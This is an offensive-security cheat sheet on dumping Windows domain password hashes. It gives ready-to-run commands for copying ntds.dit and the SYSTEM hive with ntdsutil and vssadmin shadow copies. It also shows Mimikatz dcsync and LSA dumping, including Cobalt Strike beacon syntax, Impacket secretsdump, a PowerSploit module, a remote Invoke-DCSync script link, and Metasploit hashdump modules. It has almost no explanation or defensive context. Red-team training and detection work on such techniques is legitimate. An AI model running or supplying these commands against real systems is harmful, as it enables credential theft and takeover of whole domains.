# Dumping Domain Hashes 

- Stored on disk in NTLM 
- Older versions of windows may also store using LM
- C:\Windows\NTDS\ntds.dit
- C:\windows\system32\config\SYSTEM

## NTDSUTIL

- Microsoft built in tool
- Automatically finds the files, takes a volume shadow copy

`C:\> ntdsutil`

```
C:\> ntdsutil
activate instanse ntds
ifm
create full c:\audit
quit
quit
```



- Creates a folder C:\audit containing the ntds.dit and SYSTEM file 

## VSSAdmin

- Create a Volume shadow copy

`vssadmin create shadow /for=C:`

- Extract NTDS.dit from VSC

`copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\ntds.dit C:\audit\ntds.dit`

- Copy SYSTEM file 

`REG SAVE HKLM\SYSTEM C:\audit\SYSTEM`

`copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\SYSTEM C:\audit\SYSTEM`

## Mimikatz

`lsadump::dcsync /domain:blah.blah /all /csv`

- Against a specific user:

`lsadump::dcsync /domain:blah.blah /user:test`

- Run the folllowing on the domain controller

```
privilege::debug
lsadump::lsa /inject
```

### Mimikatz CS

* Mimikatz executes in a temporary process that is then destroyed. So you need to chain commands together. 

```
mimikatz token::elevate ; lsadump::sam
mimikatz !sekurlsa::logonpasswords
```

* To elevate the beacon to SYSTEM append `!` to the command like `!lsadump::sam`

* To do a dcsync the `@` caracter is needed to interact with the remote system `mimikatz @lsadump::dcsync /user:<username>

## Impacket

- With domain admin user:

`secretsdump.py -just-dc-ntlm <domain>/<user>@<domain-controller> -outfile file`

- Drop the -just-dc-ntlm if you also want LSASS secrets 

- Offline mode with NTDS.dit and SYSEM hive

`secretsdump.py -system SYSTEM -ntds NTDS.dit LOCAL`

## Powersploit

https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/VolumeShadowCopyTools.ps1

```
Import-Module .\VolumeShadowCopyTools.ps1
New-VolumeShadowCopy -Volume C:\
Get-VolumeShadowCopy
```

## Invoke-DCSync

https://gist.githubusercontent.com/monoxgas/9d238accd969550136db/raw/7806cc26744b6025e8f1daf616bc359cb6a11965/Invoke-DCSync.ps1

`Invoke-DCSync`

`Invoke-DCSync -PWDumpFormat`

## Metasploit

`auxiliary/admin/smb/psexec_ntdsgrab`

`windows/gather/credentials/domain_hashdump`

From inside meterpreter:

`hashdump`



